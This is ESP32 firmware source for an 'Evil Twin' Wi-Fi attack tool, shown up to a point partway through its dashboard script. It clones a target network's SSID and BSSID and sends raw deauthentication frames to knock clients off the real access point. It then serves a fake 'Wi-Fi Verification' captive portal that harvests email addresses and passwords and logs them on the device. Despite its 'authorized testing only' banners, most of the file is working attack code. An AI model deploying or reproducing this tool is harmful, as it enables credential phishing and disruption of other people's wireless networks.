/*
 * Garuda EvilTwin — authorized wireless audit build (ESP32-WROOM-32)
 * -----------------------------------------------------------------
 * Enhanced version of the Evil Twin lab script:
 *   - passive scan cache + target picker (by SSID or scan index)
 *   - clones the target SSID, channel and (optionally) BSSID/MAC
 *   - optional WPA2 clone passphrase (same as target so saved devices re-join)
 *   - client-aware deauthentication via esp_wifi_80211_tx + a lightweight
 *     802.11 data-frame sniffer (broadcast + per-client deauth)
 *   - captive portal with wildcard DNS hijack + credential capture
 *   - captures stored on-device (NVS ring, last 24) and printed to serial/JSON
 *   - on-device operator dashboard at http://192.168.4.1/admin
 *
 * Intended ONLY for authorized security testing on networks you own or have
 * explicit written permission to test. Use responsibly and lawfully.
 *
 * Serial CLI (115200 baud):
 *   help / menu
 *   scan                        nearby AP list (cached)
 *   json wifi                   JSON_WIFI scan for the Studio Live tab
 *   target <index|SSID>         pick a target from the scan cache
 *   pass <password> | open      set clone AP passphrase (empty = open)
 *   deauth on|off               enable/disable deauth injection
 *   start | stop                start EvilTwin / return to setup AP
 *   eviltwin status             human status summary
 *   json status                 JSON_STATUS + JSON_EVILTWIN telemetry
 *   entries | json entries      captured credentials (human / JSON)
 *   eviltwin clear              clear captured credentials
 *   eviltwin reset              forget target and return to setup AP
 *   reboot
 */
#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <esp_wifi.h>
#include <esp_mac.h>
#include <string.h>
#include <ctype.h>

static const int LED_PIN = 2;
static const int MAX_SCAN = 32;
static const int MAX_CLIENTS = 16;
static const int MAX_CREDS = 24;
static const unsigned long CLIENT_TTL_MS = 90000;
static const unsigned long DEAUTH_INTERVAL_MS = 110;
static const char *SETUP_SSID = "EvilTwin-Setup";

static Preferences prefs;
static WebServer server(80);
static DNSServer dns;

static bool serverStarted = false;
static bool dnsStarted = false;

struct ScanEntry {
  String ssid;
  uint8_t bssid[6];
  int32_t rssi;
  int channel;
  String enc;
};
static ScanEntry scanList[MAX_SCAN];
static int scanCount = 0;

struct ClientEntry {
  uint8_t mac[6];
  unsigned long lastSeen;
};
static ClientEntry clients[MAX_CLIENTS];
static volatile int clientCount = 0;
static volatile unsigned long gNow = 0;

struct CredEntry {
  String user;
  String pass;
  String ip;
  unsigned long ms;
};
static CredEntry creds[MAX_CREDS];
static int credCount = 0;
static int credNext = 0;

static bool attackActive = false;
static bool deauthEnabled = true;
static String targetSsid;
static String clonePass;
static uint8_t targetBssid[6] = {0};
static bool haveTargetBssid = false;
static int targetChannel = 1;
static uint8_t origApMac[6] = {0};

static unsigned long lastDeauthMs = 0;
static unsigned long lastLedMs = 0;
static bool ledState = false;
static uint16_t deauthSeq = 0;
static String serialBuf;

/* deferred reconfiguration so HTTP responses can flush before the AP restarts */
static bool pendingStart = false;
static bool pendingStop = false;
static unsigned long pendingAt = 0;
static String pendSsid;
static String pendPass;
static uint8_t pendBssid[6] = {0};
static bool pendHasBssid = false;
static int pendChannel = 1;
static bool pendDeauth = true;

/* ---------------- text helpers ---------------- */
static String jsonEsc(const String &s) {
  String out;
  out.reserve(s.length() + 8);
  for (size_t i = 0; i < s.length(); i++) {
    char c = s[i];
    if (c == '"' || c == '\\') { out += '\\'; out += c; }
    else if (c == '\n') out += "\\n";
    else if (c == '\r') out += "\\r";
    else if (c == '\t') out += "\\t";
    else if ((unsigned char)c < 0x20) { /* skip control chars */ }
    else out += c;
  }
  return out;
}

static String htmlEsc(const String &s) {
  String out;
  out.reserve(s.length() + 8);
  for (size_t i = 0; i < s.length(); i++) {
    char c = s[i];
    if (c == '&') out += "&amp;";
    else if (c == '<') out += "&lt;";
    else if (c == '>') out += "&gt;";
    else if (c == '"') out += "&quot;";
    else if (c == '\'') out += "&#39;";
    else out += c;
  }
  return out;
}

static String cleanField(const String &in, size_t maxLen, bool trimIt) {
  String out;
  size_t limit = in.length() < maxLen ? in.length() : maxLen;
  out.reserve(limit + 1);
  for (size_t i = 0; i < limit; i++) {
    char c = in[i];
    if ((unsigned char)c >= 0x20 && c != 0x7F) out += c;
  }
  if (trimIt) out.trim();
  return out;
}

static String macStr(const uint8_t *m) {
  char b[18];
  snprintf(b, sizeof(b), "%02X:%02X:%02X:%02X:%02X:%02X",
           m[0], m[1], m[2], m[3], m[4], m[5]);
  return String(b);
}

static bool parseMac(const String &s, uint8_t out[6]) {
  unsigned int v[6];
  if (sscanf(s.c_str(), "%x:%x:%x:%x:%x:%x",
             &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) return false;
  for (int i = 0; i < 6; i++) {
    if (v[i] > 0xFF) return false;
    out[i] = (uint8_t)v[i];
  }
  return true;
}

static bool isAllDigits(const String &s) {
  if (!s.length()) return false;
  for (size_t i = 0; i < s.length(); i++) {
    if (!isdigit((unsigned char)s[i])) return false;
  }
  return true;
}

static String encName(wifi_auth_mode_t m) {
  switch (m) {
    case WIFI_AUTH_OPEN: return "OPEN";
    case WIFI_AUTH_WEP: return "WEP";
    case WIFI_AUTH_WPA_PSK: return "WPA";
    case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK: return "WPA/WPA2";
    case WIFI_AUTH_WPA3_PSK: return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA2/WPA3";
    default: return "OTHER";
  }
}

/* ---------------- preferences ---------------- */
static void saveConfig() {
  prefs.putString("ssid", targetSsid);
  prefs.putString("pass", clonePass);
  prefs.putInt("ch", targetChannel);
  prefs.putBool("hasbssid", haveTargetBssid);
  if (haveTargetBssid) prefs.putBytes("bssid", targetBssid, 6);
  prefs.putBool("deauth", deauthEnabled);
}

static void loadConfig() {
  targetSsid = prefs.getString("ssid", "");
  clonePass = prefs.getString("pass", "");
  targetChannel = prefs.getInt("ch", 1);
  if (targetChannel < 1 || targetChannel > 13) targetChannel = 1;
  haveTargetBssid = prefs.getBool("hasbssid", false);
  if (haveTargetBssid) {
    if (prefs.getBytes("bssid", targetBssid, 6) != 6) haveTargetBssid = false;
  }
  deauthEnabled = prefs.getBool("deauth", true);
}

static void loadCreds() {
  credCount = (int)prefs.getUInt("ccount", 0);
  if (credCount > MAX_CREDS) credCount = 0;
  credNext = (int)(prefs.getUInt("cnext", 0) % MAX_CREDS);
  for (int i = 0; i < credCount; i++) {
    String key = String("c") + String(i);
    String rec = prefs.getString(key.c_str(), "");
    if (!rec.length()) continue;
    int p1 = rec.indexOf((char)0x1F);
    int p2 = p1 >= 0 ? rec.indexOf((char)0x1F, p1 + 1) : -1;
    int p3 = p2 >= 0 ? rec.indexOf((char)0x1F, p2 + 1) : -1;
    if (p3 < 0) continue;
    creds[i].user = rec.substring(0, p1);
    creds[i].pass = rec.substring(p1 + 1, p2);
    creds[i].ip = rec.substring(p2 + 1, p3);
    creds[i].ms = (unsigned long)rec.substring(p3 + 1).toInt();
  }
}

/* ---------------- status / credential JSON ---------------- */
static String buildStatusJson() {
  String j = "{";
  j += "\"app\":\"Garuda EvilTwin v1.0\",";
  j += "\"chip\":\"" + String(ESP.getChipModel()) + "\",";
  j += "\"rev\":" + String(ESP.getChipRevision()) + ",";
  j += "\"freeHeap\":" + String(ESP.getFreeHeap()) + ",";
  j += "\"uptimeSec\":" + String(millis() / 1000) + ",";
  j += "\"apSsid\":\"" + jsonEsc(attackActive ? targetSsid : String(SETUP_SSID)) + "\",";
  j += "\"apIp\":\"" + WiFi.softAPIP().toString() + "\",";
  j += "\"stations\":" + String(WiFi.softAPgetStationNum()) + ",";
  j += "\"entries\":" + String(credCount) + ",";
  j += "\"mode\":\"" + String(attackActive ? "eviltwin" : "setup") + "\",";
  j += "\"target\":\"" + jsonEsc(targetSsid) + "\",";
  j += "\"targetBssid\":\"" + (haveTargetBssid ? macStr(targetBssid) : String("")) + "\",";
  j += "\"channel\":" + String(targetChannel) + ",";
  j += "\"deauth\":" + String(deauthEnabled ? "true" : "false") + ",";
  j += "\"clients\":" + String(clientCount) + ",";
  j += "\"cloneAuth\":\"" + String(clonePass.length() ? "WPA2" : "OPEN") + "\"";
  j += "}";
  return j;
}

static String buildCredsJson() {
  String j = "{\"entries\":[";
  int start = (credCount < MAX_CREDS) ? 0 : credNext;
  for (int k = 0; k < credCount; k++) {
    int i = (start + k) % MAX_CREDS;
    if (k > 0) j += ",";
    j += "{\"user\":\"" + jsonEsc(creds[i].user) + "\",";
    j += "\"pass\":\"" + jsonEsc(creds[i].pass) + "\",";
    j += "\"ip\":\"" + jsonEsc(creds[i].ip) + "\",";
    j += "\"ms\":" + String(creds[i].ms) + "}";
  }
  j += "]}";
  return j;
}

static void addCred(const String &userIn, const String &passIn, const String &ipIn) {
  CredEntry &e = creds[credNext];
  e.user = cleanField(userIn, 120, true);
  e.pass = cleanField(passIn, 120, false);
  e.ip = cleanField(ipIn, 40, true);
  e.ms = millis();

  String rec = e.user;
  rec += (char)0x1F;
  rec += e.pass;
  rec += (char)0x1F;
  rec += e.ip;
  rec += (char)0x1F;
  rec += String(e.ms);
  String key = String("c") + String(credNext);
  prefs.putString(key.c_str(), rec);

  credNext = (credNext + 1) % MAX_CREDS;
  if (credCount < MAX_CREDS) credCount++;
  prefs.putUInt("ccount", (uint32_t)credCount);
  prefs.putUInt("cnext", (uint32_t)credNext);

  Serial.println("---------------------------");
  Serial.println("[EvilTwin] CREDENTIAL CAPTURED");
  Serial.println("User: " + e.user);
  Serial.println("Pass: " + e.pass);
  Serial.println("From: " + e.ip);
  Serial.println("---------------------------");
  Serial.println("JSON_EVILTWIN_ENTRIES:" + buildCredsJson());
}

static void clearCreds() {
  for (int i = 0; i < MAX_CREDS; i++) {
    String key = String("c") + String(i);
    prefs.remove(key.c_str());
    creds[i].user = "";
    creds[i].pass = "";
    creds[i].ip = "";
    creds[i].ms = 0;
  }
  credCount = 0;
  credNext = 0;
  prefs.putUInt("ccount", 0);
  prefs.putUInt("cnext", 0);
}

/* ---------------- Wi-Fi scan ---------------- */
static void sortScanList() {
  for (int i = 1; i < scanCount; i++) {
    ScanEntry key = scanList[i];
    int j = i - 1;
    while (j >= 0 && scanList[j].rssi < key.rssi) {
      scanList[j + 1] = scanList[j];
      j--;
    }
    scanList[j + 1] = key;
  }
}

static void doScan() {
  WiFi.mode(WIFI_AP_STA);
  int n = WiFi.scanNetworks(false, true);
  scanCount = 0;
  if (n < 0) n = 0;
  for (int i = 0; i < n && scanCount < MAX_SCAN; i++) {
    ScanEntry &e = scanList[scanCount];
    e.ssid = WiFi.SSID(i);
    const uint8_t *b = WiFi.BSSID(i);
    if (b) memcpy(e.bssid, b, 6); else memset(e.bssid, 0, 6);
    e.rssi = (int32_t)WiFi.RSSI(i);
    e.channel = (int)WiFi.channel(i);
    e.enc = encName(WiFi.encryptionType(i));
    scanCount++;
  }
  WiFi.scanDelete();
  sortScanList();
  if (attackActive) esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
  else esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
}

static String buildWifiJson() {
  int chCounts[14] = {0};
  String j = "{\"networks\":[";
  for (int i = 0; i < scanCount; i++) {
    if (i > 0) j += ",";
    int ch = scanList[i].channel;
    if (ch >= 1 && ch <= 13) chCounts[ch]++;
    j += "{\"ssid\":\"" + jsonEsc(scanList[i].ssid) + "\",";
    j += "\"bssid\":\"" + macStr(scanList[i].bssid) + "\",";
    j += "\"rssi\":" + String(scanList[i].rssi) + ",";
    j += "\"ch\":" + String(ch) + ",";
    j += "\"enc\":\"" + jsonEsc(scanList[i].enc) + "\"}";
  }
  j += "],\"channels\":[";
  for (int c = 1; c <= 13; c++) {
    if (c > 1) j += ",";
    j += String(chCounts[c]);
  }
  j += "]}";
  return j;
}

static bool lookupScanSsid(const String &ssid, uint8_t outBssid[6], bool *hasBssid, int *outCh) {
  for (int i = 0; i < scanCount; i++) {
    if (scanList[i].ssid == ssid) {
      memcpy(outBssid, scanList[i].bssid, 6);
      *hasBssid = true;
      *outCh = scanList[i].channel;
      return true;
    }
  }
  return false;
}

/* ---------------- deauth + client sniffer ---------------- */
struct __attribute__((packed)) DeauthFrame {
  uint8_t fc[2];
  uint8_t dur[2];
  uint8_t a1[6];
  uint8_t a2[6];
  uint8_t a3[6];
  uint8_t seq[2];
  uint8_t reason[2];
};

static const uint8_t BCAST[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

static void sendDeauthFrame(const uint8_t *dst, const uint8_t *src, const uint8_t *bssid) {
  DeauthFrame f;
  f.fc[0] = 0xC0; f.fc[1] = 0x00;
  f.dur[0] = 0x00; f.dur[1] = 0x00;
  memcpy(f.a1, dst, 6);
  memcpy(f.a2, src, 6);
  memcpy(f.a3, bssid, 6);
  uint16_t sc = deauthSeq++;
  f.seq[0] = (uint8_t)((sc & 0x0F) << 4);
  f.seq[1] = (uint8_t)((sc >> 4) & 0xFF);
  f.reason[0] = 0x07; f.reason[1] = 0x00;
  esp_wifi_80211_tx(WIFI_IF_AP, &f, (int)sizeof(f), false);
}

static void IRAM_ATTR wifiSnifferCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (!attackActive || !deauthEnabled) return;
  if (type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  if (pkt->rx_ctrl.sig_len < 24) return;
  const uint8_t *p = pkt->payload;
  if (((p[0] >> 2) & 0x03) != 2) return;  /* data frame */
  uint8_t fc1 = p[1];
  bool tods = (fc1 & 0x01) != 0;
  bool fromds = (fc1 & 0x02) != 0;
  const uint8_t *bssid = nullptr;
  const uint8_t *client = nullptr;
  if (tods && !fromds) {
    bssid = p + 4;   /* addr1 = BSSID */
    client = p + 10; /* addr2 = client */
  } else if (!tods && fromds) {
    client = p + 4;  /* addr1 = client */
    bssid = p + 10;  /* addr2 = BSSID */
  } else {
    return;
  }
  if (memcmp(bssid, targetBssid, 6) != 0) return;
  if (client[0] & 0x01) return; /* skip multicast/broadcast */
  unsigned long now = gNow;
  int n = clientCount;
  for (int i = 0; i < n; i++) {
    if (memcmp(clients[i].mac, client, 6) == 0) {
      clients[i].lastSeen = now;
      return;
    }
  }
  if (n < MAX_CLIENTS) {
    memcpy(clients[n].mac, client, 6);
    clients[n].lastSeen = now;
    clientCount = n + 1;
  }
}

static void startSniffer() {
  wifi_promiscuous_filter_t filter;
  memset(&filter, 0, sizeof(filter));
  filter.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_rx_cb(wifiSnifferCb);
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous(true);
}

static void stopSniffer() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  clientCount = 0;
}

static void deauthTick() {
  if (!attackActive || !deauthEnabled) return;
  unsigned long now = millis();
  if (now - lastDeauthMs < DEAUTH_INTERVAL_MS) return;
  lastDeauthMs = now;

  esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);

  const uint8_t *bssid = targetBssid;
  uint8_t fallback[6];
  if (!haveTargetBssid) {
    esp_wifi_get_mac(WIFI_IF_AP, fallback);
    bssid = fallback;
  }

  /* broadcast AP -> all clients (2x) */
  sendDeauthFrame(BCAST, bssid, bssid);
  sendDeauthFrame(BCAST, bssid, bssid);

  /* per-client deauth learned from the passive sniffer */
  int n = clientCount;
  for (int i = 0; i < n; i++) {
    if (now - clients[i].lastSeen > CLIENT_TTL_MS) continue;
    sendDeauthFrame(clients[i].mac, bssid, bssid); /* AP -> client */
    sendDeauthFrame(bssid, clients[i].mac, bssid); /* client -> AP */
  }
}

/* ---------------- AP lifecycle ---------------- */
static bool startAp(const String &ssid, const String &pass, int channel, const uint8_t *cloneMac) {
  WiFi.softAPdisconnect(true);
  delay(100);
  WiFi.mode(WIFI_AP_STA);
  if (cloneMac) {
    if (esp_wifi_set_mac(WIFI_IF_AP, cloneMac) != ESP_OK) {
      Serial.println("WARN: could not clone BSSID (using board MAC)");
    }
  }
  bool ok = WiFi.softAP(ssid.c_str(), pass.length() ? pass.c_str() : nullptr,
                        channel, 0, 8);
  if (!ok) {
    Serial.println("WARN: softAP failed with cloned MAC, retrying with board MAC");
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_AP_STA);
    esp_wifi_set_mac(WIFI_IF_AP, origApMac);
    ok = WiFi.softAP(ssid.c_str(), pass.length() ? pass.c_str() : nullptr,
                     channel, 0, 8);
  }
  delay(80);
  return ok;
}

static void startSetupAp() {
  attackActive = false;
  stopSniffer();
  if (dnsStarted) { dns.stop(); dnsStarted = false; }
  startAp(String(SETUP_SSID), String(""), 1, origApMac);
  dns.start(53, "*", WiFi.softAPIP());
  dnsStarted = true;
  Serial.println("Setup AP : " + String(SETUP_SSID) + " (open)");
  Serial.println("Dashboard: http://" + WiFi.softAPIP().toString() + "/admin");
}

static void configureAndStart(const String &ssidIn,
                              const uint8_t *bssid,
                              int channel,
                              const String &passIn,
                              bool de) {
  String ssid = cleanField(ssidIn, 32, true);
  if (!ssid.length()) {
    Serial.println("ERR: target SSID is empty. Use 'target <SSID|index>' first.");
    return;
  }
  if (ssid.length() > 32) ssid = ssid.substring(0, 32);
  String pass = passIn;
  if (pass.length() > 0 && (pass.length() < 8 || pass.length() > 63)) {
    Serial.println("WARN: clone passphrase must be 8-63 chars; using open AP");
    pass = "";
  }
  targetSsid = ssid;
  clonePass = pass;
  targetChannel = (channel >= 1 && channel <= 13) ? channel : 1;
  haveTargetBssid = (bssid != nullptr);
  if (bssid) memcpy(targetBssid, bssid, 6);
  deauthEnabled = de;
  saveConfig();

  stopSniffer();
  if (dnsStarted) { dns.stop(); dnsStarted = false; }
  attackActive = false;
  bool ok = startAp(targetSsid, clonePass, targetChannel, haveTargetBssid ? targetBssid : nullptr);
  if (!ok) {
    Serial.println("ERR: failed to start EvilTwin softAP");
    startSetupAp();
    return;
  }
  dns.start(53, "*", WiFi.softAPIP());
  dnsStarted = true;
  attackActive = true;
  lastDeauthMs = 0;
  esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
  if (deauthEnabled) startSniffer();

  Serial.println("=== EvilTwin ACTIVE (authorized lab use only) ===");
  Serial.println("Target  : " + targetSsid + " | ch " + String(targetChannel) +
                 " | bssid " + (haveTargetBssid ? macStr(targetBssid) : String("(board MAC)")));
  Serial.println("Clone AP: " + targetSsid + " (" + (clonePass.length() ? "WPA2" : "OPEN") + ")");
  Serial.println("Deauth  : " + String(deauthEnabled ? "ON" : "OFF"));
  Serial.println("Portal  : http://" + WiFi.softAPIP().toString() + "/");
  Serial.println("Admin   : http://" + WiFi.softAPIP().toString() + "/admin");
  Serial.println("JSON_EVILTWIN:" + buildStatusJson());
}

static void stopAttack() {
  stopSniffer();
  attackActive = false;
  if (dnsStarted) { dns.stop(); dnsStarted = false; }
  WiFi.softAPdisconnect(true);
  delay(100);
  startAp(String(SETUP_SSID), String(""), 1, origApMac);
  dns.start(53, "*", WiFi.softAPIP());
  dnsStarted = true;
  Serial.println("EvilTwin stopped. Setup AP: " + String(SETUP_SSID) + " (open)");
  Serial.println("Dashboard: http://" + WiFi.softAPIP().toString() + "/admin");
  Serial.println("JSON_EVILTWIN:" + buildStatusJson());
}

/* ---------------- captive portal pages ---------------- */
static const char PORTAL_HTML[] PROGMEM = R"rawliteral(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Wi-Fi Verification</title>
<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;background:#eef2f7;color:#1f2937;font-family:system-ui,-apple-system,"Segoe UI",sans-serif;padding:18px}
.card{width:100%;max-width:400px;background:#fff;border:1px solid #e2e8f0;border-radius:18px;padding:26px 22px;box-shadow:0 24px 60px -30px rgba(15,23,42,.45)}
.wifi{width:48px;height:48px;border-radius:14px;background:#2563eb;color:#fff;display:grid;place-items:center;font-size:22px;margin:0 auto 12px;font-weight:800}
h1{font-size:20px;text-align:center;margin:0 0 6px}
.sub{font-size:13px;color:#64748b;text-align:center;margin:0 0 18px;line-height:1.5}
.net{font-weight:700;color:#0f172a}
label{display:block;font-size:11px;letter-spacing:.08em;text-transform:uppercase;color:#64748b;margin:12px 0 6px;font-weight:700}
input{width:100%;height:44px;border-radius:10px;border:1px solid #cbd5e1;background:#f8fafc;color:#0f172a;padding:0 12px;font-size:14px;outline:none}
input:focus{border-color:#2563eb;background:#fff;box-shadow:0 0 0 3px rgba(37,99,235,.16)}
button{width:100%;height:46px;margin-top:18px;border:0;border-radius:10px;background:#2563eb;color:#fff;font-size:14px;font-weight:800;cursor:pointer}
button:active{transform:translateY(1px)}
.foot{margin-top:14px;font-size:11px;color:#94a3b8;text-align:center}
</style></head><body>
<div class="card">
  <div class="wifi">W</div>
  <h1>Wi-Fi Verification</h1>
  <p class="sub">Your session for <span class="net">{{SSID}}</span> needs to be verified. Enter your account details to reconnect.</p>
  <form action="/login" method="POST" autocomplete="on">
    <label for="u">Email or username</label>
    <input id="u" type="text" name="username" placeholder="name@example.com" autocapitalize="off" autocomplete="username" required>
    <label for="p">Password</label>
    <input id="p" type="password" name="password" placeholder="Password" autocomplete="current-password" required>
    <button type="submit">Connect</button>
  </form>
  <div class="foot">Secure network verification</div>
</div></body></html>)rawliteral";

static const char SUCCESS_HTML[] PROGMEM = R"rawliteral(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Connected</title>
<style>
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;background:#eef2f7;color:#1f2937;font-family:system-ui,-apple-system,sans-serif;padding:18px}
.card{width:100%;max-width:380px;background:#fff;border:1px solid #e2e8f0;border-radius:18px;padding:30px 22px;text-align:center;box-shadow:0 24px 60px -30px rgba(15,23,42,.45)}
.tick{width:52px;height:52px;border-radius:50%;background:#16a34a;color:#fff;display:grid;place-items:center;margin:0 auto 14px;font-size:26px;font-weight:800}
h1{font-size:20px;margin:0 0 8px}p{font-size:13px;color:#64748b;margin:0;line-height:1.55}
</style></head><body><div class="card"><div class="tick">&#10003;</div>
<h1>Connected!</h1><p>You can now browse the internet.</p></div></body></html>)rawliteral";

static const char ADMIN_HTML[] PROGMEM = R"rawliteral(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Garuda EvilTwin · Lab Dashboard</title>
<style>
:root{--bg:#0b0f17;--card:#121826;--border:#1f2937;--text:#e5e7eb;--muted:#94a3b8;--accent:#f59e0b;--cyan:#38bdf8;--red:#ef4444;--green:#22c55e}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--text);font-family:system-ui,-apple-system,sans-serif;padding:14px}
.wrap{max-width:1020px;margin:0 auto}
.header{display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px;padding:16px;background:linear-gradient(135deg,#121826,#1a2337);border:1px solid var(--border);border-radius:14px;margin-bottom:12px}
.title{font-size:19px;font-weight:900;letter-spacing:.5px;color:var(--accent)}
.sub{font-size:12px;color:var(--muted)}
.warn{font-size:11px;color:#fbbf24;background:#1c1917;border:1px solid #44403c;border-radius:8px;padding:7px 10px;margin-bottom:12px}
.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(135px,1fr));gap:10px;margin-bottom:12px}
.stat{background:var(--card);border:1px solid var(--border);border-radius:12px;padding:11px}
.k{font-size:10px;color:var(--muted);text-transform:uppercase;letter-spacing:.06em}
.v{font-size:16px;font-weight:800;margin-top:4px;color:var(--cyan);word-break:break-word}
.card{background:var(--card);border:1px solid var(--border);border-radius:12px;padding:15px;margin-bottom:12px}
h2{margin:0 0 4px;font-size:15px}
.muted{font-size:12px;color:var(--muted)}
label{display:block;font-size:10px;letter-spacing:.07em;text-transform:uppercase;color:var(--muted);margin:10px 0 4px;font-weight:700}
input,select{width:100%;height:38px;border-radius:8px;border:1px solid #334155;background:#0b1220;color:var(--text);padding:0 10px;font-size:13px;outline:none}
input:focus,select:focus{border-color:var(--accent)}
.row{display:grid;grid-template-columns:repeat(auto-fit,minmax(160px,1fr));gap:10px}
.check{display:flex;align-items:center;gap:8px;margin-top:12px;font-size:13px;color:var(--text)}
.check input{width:auto;height:auto}
button{border:0;border-radius:8px;padding:9px 13px;font-weight:800;font-size:13px;cursor:pointer}
.primary{background:var(--accent);color:#111827}
.danger{background:var(--red);color:#fff}
.ghost{background:#1e293b;color:var(--text);border:1px solid #334155}
.btnRow{display:flex;gap:8px;flex-wrap:wrap;margin-top:14px}
table{width:100%;border-collapse:collapse;font-size:12px;margin-top:10px}
th,td{padding:7px 6px;border-bottom:1px solid var(--border);text-align:left;vertical-align:top}
th{color:var(--muted);font-size:11px}
.sel{background:#1e293b;color:var(--cyan);border:1px solid #334155;border-radius:6px;padding:4px 8px;font-size:11px;cursor:pointer}
.empty{color:var(--muted);font-size:12px}
.pill{display:inline-block;padding:3px 9px;border-radius:999px;font-size:11px;background:#1e293b;color:var(--cyan)}
.pill.on{background:#052e16;color:var(--green)}
.pill.off{background:#2a1215;color:var(--red)}
</style></head><body><div class="wrap">
<div class="header">
  <div><div class="title">GARUDA EVILTWIN</div><div class="sub">Authorized wireless audit · target clone · captive portal capture</div></div>
  <div class="pill" id="modePill">connecting...</div>
</div>
<div class="warn">AUTHORIZED TESTING ONLY. Use this build only on networks you own or have explicit written permission to test.</div>

<div class="grid">
  <div class="stat"><div class="k">Mode</div><div class="v" id="sMode">--</div></div>
  <div class="stat"><div class="k">Target SSID</div><div class="v" id="sTarget">--</div></div>
  <div class="stat"><div class="k">Channel</div><div class="v" id="sCh">--</div></div>
  <div class="stat"><div class="k">Deauth</div><div class="v" id="sDeauth">--</div></div>
  <div class="stat"><div class="k">Clients seen</div><div class="v" id="sClients">--</div></div>
  <div class="stat"><div class="k">Captures</div><div class="v" id="sEntries">--</div></div>
</div>

<div class="card">
  <h2>Target &amp; launch</h2>
  <div class="muted">Pick a scanned network or enter one manually. The clone uses the target SSID, channel and (if known) BSSID.</div>
  <div class="row">
    <div>
      <label for="netSelect">Scanned networks</label>
      <select id="netSelect" onchange="pickNet()"><option value="">Scan to list networks...</option></select>
    </div>
    <div>
      <label for="tSsid">Target SSID</label>
      <input id="tSsid" maxlength="32" placeholder="Target network name">
    </div>
    <div>
      <label for="tCh">Channel</label>
      <input id="tCh" type="number" min="1" max="13" value="1">
    </div>
  </div>
  <div class="row">
    <div>
      <label for="tBssid">Target BSSID (optional clone)</label>
      <input id="tBssid" placeholder="AA:BB:CC:DD:EE:FF">
    </div>
    <div>
      <label for="tPass">Clone passphrase (blank = open AP)</label>
      <input id="tPass" maxlength="63" placeholder="Same WPA2 key = saved devices re-join">
    </div>
  </div>
  <label class="check"><input type="checkbox" id="tDeauth" checked> Active deauthentication (disrupts the real AP - authorized lab only)</label>
  <div class="btnRow">
    <button class="primary" onclick="startAttack()">Start EvilTwin</button>
    <button class="ghost" onclick="scanNets()">Scan networks</button>
    <button class="danger" onclick="stopAttack()">Stop / setup AP</button>
  </div>
  <div class="muted" id="msg" style="margin-top:9px"></div>
</div>

<div class="card">
  <h2>Captured credentials</h2>
  <div class="muted">Stored on this device only (last 24 entries). Also printed to the serial console.</div>
  <div class="btnRow">
    <button class="ghost" onclick="loadEntries()">Refresh</button>
    <button class="danger" onclick="clearEntries()">Clear</button>
  </div>
  <div style="overflow-x:auto">
  <table><thead><tr><th>User / Email</th><th>Password</th><th>Client IP</th><th>Time</th></tr></thead>
  <tbody id="entryRows"><tr><td colspan="4" class="empty">No captures yet.</td></tr></tbody></table>
  </div>
</div>

<div class="card">
  <h2>Nearby networks</h2>
  <div class="muted">Scan result from this board (may briefly change channel).</div>
  <div style="overflow-x:auto">
  <table><thead><tr><th>SSID</th><th>CH</th><th>RSSI</th><th>Security</th><th>BSSID</th><th></th></tr></thead>
  <tbody id="netRows"><tr><td colspan="6" class="empty">Click "Scan networks" to begin.</td></tr></tbody></table>
  </div>
</div>
</div>
<script>
function esc(s){return String(s==null?'':s).replace(/[&<>"']/g,function(c){return{'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c];});}
function up(ms){var s=Math.floor((ms||0)/1000),h=Math.floor(s/3600),m=Math.floor((s%3600)/60);return h?h+'h '+m+'m':(m?m+'m '+(s%60)+'s':(s%60)+'s');}
var scanCache=[];
function fmt(r){return (r<=-90?'weak':(r<=-70?'fair':'strong'));}
async function loadStatus(){
  try{
    var d=await (await fetch('/api/status')).json();
    var on=d.mode==='eviltwin';
    var pill=document.getElementById('modePill');
    pill.textContent=on?'EvilTwin ACTIVE':'Setup mode';
    pill.className='pill '+(on?'on':'off');
    document.getElementById('sMode').textContent=d.mode;
    document.getElementById('sTarget').textContent=d.target||'(none)';
    document.getElementById('sCh').textContent=d.channel;
    document.getElementById('sDeauth').textContent=(d.deauth?'ON':'OFF')+' / '+(d.cloneAuth||'OPEN');
    document.getElementById('sClients').textContent=d.clients+' (AP '+d.stations+')';
    document.getElementById('sEntries').textContent=d.entries;
    if(document.activeElement!==document.getElementById('tSsid') && !document.getElementById('tSsid').value){
      document.getElementById('tSsid').value=d.target||'';
      document.getElementById('tCh').value=d.channel||1;
      if(d.targetBssid) document.getElementById('tBssid').value=d.targetBssid;
      document.getElementById('tDeauth').checked=!!d.deauth;
    }
  }catch(e){}
}
async function scanNets(){
  document.getElementById('msg').textContent='Scanning 2.4 GHz...';
  try{
    var d=await (await fetch('/api/scan')).json();
    scanCache=d.networks||[];
    var sel=document.getElementById('netSelect');
